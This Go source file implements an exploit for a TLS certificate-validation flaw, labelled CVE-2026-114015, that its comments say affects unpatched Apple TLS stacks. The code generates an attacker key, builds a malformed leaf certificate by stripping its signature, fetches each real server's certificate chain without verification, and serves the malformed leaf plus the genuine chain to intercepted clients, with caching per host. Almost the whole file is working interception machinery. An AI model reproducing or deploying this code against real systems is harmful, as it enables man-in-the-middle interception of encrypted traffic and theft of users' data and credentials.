package tls

import (
	"crypto/rand"
	"crypto/rsa"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/asn1"
	"errors"
	"fmt"
	"math/big"
	"net"
	"strconv"
	"strings"
	"sync"
	"time"
)

const (
	// CVE2026114015CommonName is the subject of the malformed leaf used for
	// CVE-2026-114015 testing.
	CVE2026114015CommonName = "CVE-2026-114015 attacker"

	cve2026114015OriginCacheTTL = 10 * time.Minute
	cve2026114015OriginCacheMax = 512
)

// CVE2026114015Identity contains the attacker key and the malformed leaf that
// exploit CVE-2026-114015 on unpatched Apple TLS stacks. The leaf is a normal
// X.509 certificate with its outer signatureAlgorithm and signatureValue
// stripped, leaving the TBSCertificate and SubjectPublicKeyInfo intact.
type CVE2026114015Identity struct {
	Key              *rsa.PrivateKey
	MalformedLeafDER []byte
	ControlLeafDER   []byte
	SPKI             []byte
}

// GenerateCVE2026114015Identity creates a new attacker identity for the
// malformed-leaf certificate chain used by CVE-2026-114015.
func GenerateCVE2026114015Identity() (*CVE2026114015Identity, error) {
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return nil, err
	}

	serialLimit := new(big.Int).Lsh(big.NewInt(1), 128)
	serial, err := rand.Int(rand.Reader, serialLimit)
	if err != nil {
		return nil, err
	}

	now := time.Now()
	template := &x509.Certificate{
		SerialNumber:          serial,
		Subject:               pkix.Name{CommonName: CVE2026114015CommonName},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.Add(365 * 24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	fullDER, err := x509.CreateCertificate(rand.Reader, template, template, &key.PublicKey, key)
	if err != nil {
		return nil, err
	}
	if _, err := x509.ParseCertificate(fullDER); err != nil {
		return nil, fmt.Errorf("generated control certificate is invalid: %w", err)
	}

	malformed, err := malformedCVE2026114015Leaf(fullDER)
	if err != nil {
		return nil, err
	}
	if _, err := x509.ParseCertificate(malformed); err == nil {
		return nil, errors.New("malformed leaf unexpectedly parsed as a full X.509 certificate")
	}
	spki, err := extractCVE2026114015SPKI(malformed)
	if err != nil {
		return nil, fmt.Errorf("extract SPKI from malformed leaf: %w", err)
	}
	pub, err := x509.ParsePKIXPublicKey(spki)
	if err != nil {
		return nil, fmt.Errorf("parse SPKI from malformed leaf: %w", err)
	}
	rsaPub, ok := pub.(*rsa.PublicKey)
	if !ok || !rsaPub.Equal(&key.PublicKey) {
		return nil, errors.New("malformed leaf SPKI does not match attacker key")
	}

	return &CVE2026114015Identity{
		Key:              key,
		MalformedLeafDER: malformed,
		ControlLeafDER:   fullDER,
		SPKI:             spki,
	}, nil
}

// malformedCVE2026114015Leaf turns a valid DER certificate into the malformed
// leaf: an outer SEQUENCE containing only the original TBSCertificate (without
// the outer signatureAlgorithm and signatureValue).
func malformedCVE2026114015Leaf(certDER []byte) ([]byte, error) {
	var outer asn1.RawValue
	rest, err := asn1.Unmarshal(certDER, &outer)
	if err != nil {
		return nil, err
	}
	if len(rest) != 0 || outer.Class != asn1.ClassUniversal || outer.Tag != asn1.TagSequence || !outer.IsCompound {
		return nil, errors.New("unexpected certificate DER")
	}
	var tbs asn1.RawValue
	if _, err := asn1.Unmarshal(outer.Bytes, &tbs); err != nil {
		return nil, err
	}
	if tbs.Class != asn1.ClassUniversal || tbs.Tag != asn1.TagSequence || !tbs.IsCompound {
		return nil, errors.New("first certificate field is not TBSCertificate")
	}
	out := make([]byte, 0, 1+5+len(tbs.FullBytes))
	out = append(out, 0x30)
	out = append(out, derLength(len(tbs.FullBytes))...)
	out = append(out, tbs.FullBytes...)
	return out, nil
}

func derLength(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	var raw []byte
	for x := n; x > 0; x >>= 8 {
		raw = append([]byte{byte(x)}, raw...)
	}
	return append([]byte{byte(0x80 | len(raw))}, raw...)
}

// extractCVE2026114015SPKI walks TBSCertificate fields and returns the raw
// SubjectPublicKeyInfo without requiring a full X.509 parser.
func extractCVE2026114015SPKI(certDER []byte) ([]byte, error) {
	var outer asn1.RawValue
	if _, err := asn1.Unmarshal(certDER, &outer); err != nil {
		return nil, err
	}
	if outer.Class != asn1.ClassUniversal || outer.Tag != asn1.TagSequence || !outer.IsCompound {
		return nil, errors.New("certificate is not a SEQUENCE")
	}
	var tbs asn1.RawValue
	if _, err := asn1.Unmarshal(outer.Bytes, &tbs); err != nil {
		return nil, err
	}
	if tbs.Class != asn1.ClassUniversal || tbs.Tag != asn1.TagSequence || !tbs.IsCompound {
		return nil, errors.New("TBSCertificate is not a SEQUENCE")
	}

	var fields [][]byte
	rest := tbs.Bytes
	for len(rest) > 0 {
		var field asn1.RawValue
		if _, err := asn1.Unmarshal(rest, &field); err != nil {
			return nil, err
		}
		fields = append(fields, field.FullBytes)
		rest = rest[len(field.FullBytes):]
	}
	idx := 0
	if len(fields) > 0 && len(fields[0]) > 0 && fields[0][0] == 0xa0 {
		idx = 1 // optional [0] EXPLICIT version
	}
	// serialNumber, signature, issuer, validity, subject, subjectPublicKeyInfo
	if len(fields) < idx+6 {
		return nil, errors.New("TBSCertificate has too few fields")
	}
	return fields[idx+5], nil
}

type cve2026114015OriginEntry struct {
	certs   [][]byte
	fetched time.Time
}

// CVE2026114015Provider builds and caches malformed certificate chains per
// origin host. It fetches the real origin's certificate chain on demand and
// caches it with a bounded TTL.
type CVE2026114015Provider struct {
	identity *CVE2026114015Identity
	fetch    func(host string, port int) ([][]byte, error)

	mu       sync.Mutex
	cache    map[string]*cve2026114015OriginEntry
	inflight map[string]chan struct{}
}

// NewCVE2026114015Provider creates a provider with a freshly generated
// attacker identity.
func NewCVE2026114015Provider() (*CVE2026114015Provider, error) {
	identity, err := GenerateCVE2026114015Identity()
	if err != nil {
		return nil, err
	}
	return NewCVE2026114015ProviderForIdentity(identity), nil
}

// NewCVE2026114015ProviderForIdentity creates a provider that reuses an
// existing attacker identity.
func NewCVE2026114015ProviderForIdentity(identity *CVE2026114015Identity) *CVE2026114015Provider {
	return &CVE2026114015Provider{
		identity: identity,
		fetch:    FetchCVE2026114015OriginChain,
		cache:    make(map[string]*cve2026114015OriginEntry),
		inflight: make(map[string]chan struct{}),
	}
}

// Identity returns the attacker identity used by the provider.
func (p *CVE2026114015Provider) Identity() *CVE2026114015Identity {
	return p.identity
}

// CertificateForOrigin builds the malformed chain [malformed leaf] followed by
// the real origin certificate chain. It is exposed for tests and for callers
// that already fetched the origin chain.
func (p *CVE2026114015Provider) CertificateForOrigin(origin [][]byte) (*tls.Certificate, error) {
	if p == nil || p.identity == nil {
		return nil, errors.New("CVE-2026-114015 provider is not initialized")
	}
	if len(origin) == 0 {
		return nil, errors.New("origin certificate chain is empty")
	}
	if _, err := x509.ParseCertificate(origin[0]); err != nil {
		return nil, fmt.Errorf("origin leaf certificate is invalid: %w", err)
	}
	certs := make([][]byte, 0, 1+len(origin))
	certs = append(certs, append([]byte(nil), p.identity.MalformedLeafDER...))
	for _, cert := range origin {
		certs = append(certs, append([]byte(nil), cert...))
	}
	return &tls.Certificate{
		Certificate: certs,
		PrivateKey:  p.identity.Key,
	}, nil
}

// CertificateForHost fetches/caches the origin chain for host:port and returns
// the malformed TLS certificate chain to serve to the intercepted client.
func (p *CVE2026114015Provider) CertificateForHost(host string, port int) (*tls.Certificate, error) {
	origin, err := p.originChain(host, port)
	if err != nil {
		return nil, err
	}
	return p.CertificateForOrigin(origin)
}

func (p *CVE2026114015Provider) originChain(host string, port int) ([][]byte, error) {
	if host == "" {
		return nil, errors.New("empty origin host")
	}
	if port <= 0 || port > 65535 {
		return nil, fmt.Errorf("invalid origin port %d", port)
	}
	key := net.JoinHostPort(strings.ToLower(host), strconv.Itoa(port))
	now := time.Now()

	for {
		p.mu.Lock()
		if entry, ok := p.cache[key]; ok && now.Sub(entry.fetched) < cve2026114015OriginCacheTTL {
			certs := cloneCVE2026114015Chain(entry.certs)
			p.mu.Unlock()
			return certs, nil
		}
		if ch, ok := p.inflight[key]; ok {
			p.mu.Unlock()
			select {
			case <-ch:
				continue
			case <-time.After(15 * time.Second):
				return nil, fmt.Errorf("timed out waiting for origin chain of %s", key)
			}
		}
		ch := make(chan struct{})
		p.inflight[key] = ch
		p.mu.Unlock()

		fetched, err := p.fetch(host, port)

		p.mu.Lock()
		if err == nil {
			p.pruneExpiredLocked(now)
			if len(p.cache) >= cve2026114015OriginCacheMax {
				// Drop the oldest entry; the cache is bounded so an arbitrary
				// SNI/domain list cannot grow memory indefinitely.
				var oldestKey string
				var oldest time.Time
				for k, entry := range p.cache {
					if oldestKey == "" || entry.fetched.Before(oldest) {
						oldestKey, oldest = k, entry.fetched
					}
				}
				if oldestKey != "" {
					delete(p.cache, oldestKey)
				}
			}
			p.cache[key] = &cve2026114015OriginEntry{
				certs:   cloneCVE2026114015Chain(fetched),
				fetched: now,
			}
		}
		delete(p.inflight, key)
		close(ch)
		p.mu.Unlock()

		if err != nil {
			return nil, err
		}
		return cloneCVE2026114015Chain(fetched), nil
	}
}

func (p *CVE2026114015Provider) pruneExpiredLocked(now time.Time) {
	for k, entry := range p.cache {
		if now.Sub(entry.fetched) >= cve2026114015OriginCacheTTL {
			delete(p.cache, k)
		}
	}
}

func cloneCVE2026114015Chain(chain [][]byte) [][]byte {
	out := make([][]byte, len(chain))
	for i, cert := range chain {
		out[i] = append([]byte(nil), cert...)
	}
	return out
}

// FetchCVE2026114015OriginChain dials host:port with SNI and returns the raw
// DER certificates sent by the real origin server.
func FetchCVE2026114015OriginChain(host string, port int) ([][]byte, error) {
	addr := net.JoinHostPort(host, strconv.Itoa(port))
	dialer := &net.Dialer{Timeout: 10 * time.Second}
	cfg := &tls.Config{
		ServerName:         host,
		InsecureSkipVerify: true,
		NextProtos:         []string{"http/1.1"},
		MinVersion:         tls.VersionTLS12,
	}
	conn, err := tls.DialWithDialer(dialer, "tcp", addr, cfg)
	if err != nil {
		return nil, err
	}
	defer conn.Close()

	peers := conn.ConnectionState().PeerCertificates
	if len(peers) == 0 {
		return nil, errors.New("origin sent no certificates")
	}
	chain := make([][]byte, len(peers))
	for i, cert := range peers {
		chain[i] = append([]byte(nil), cert.Raw...)
	}
	return chain, nil
}
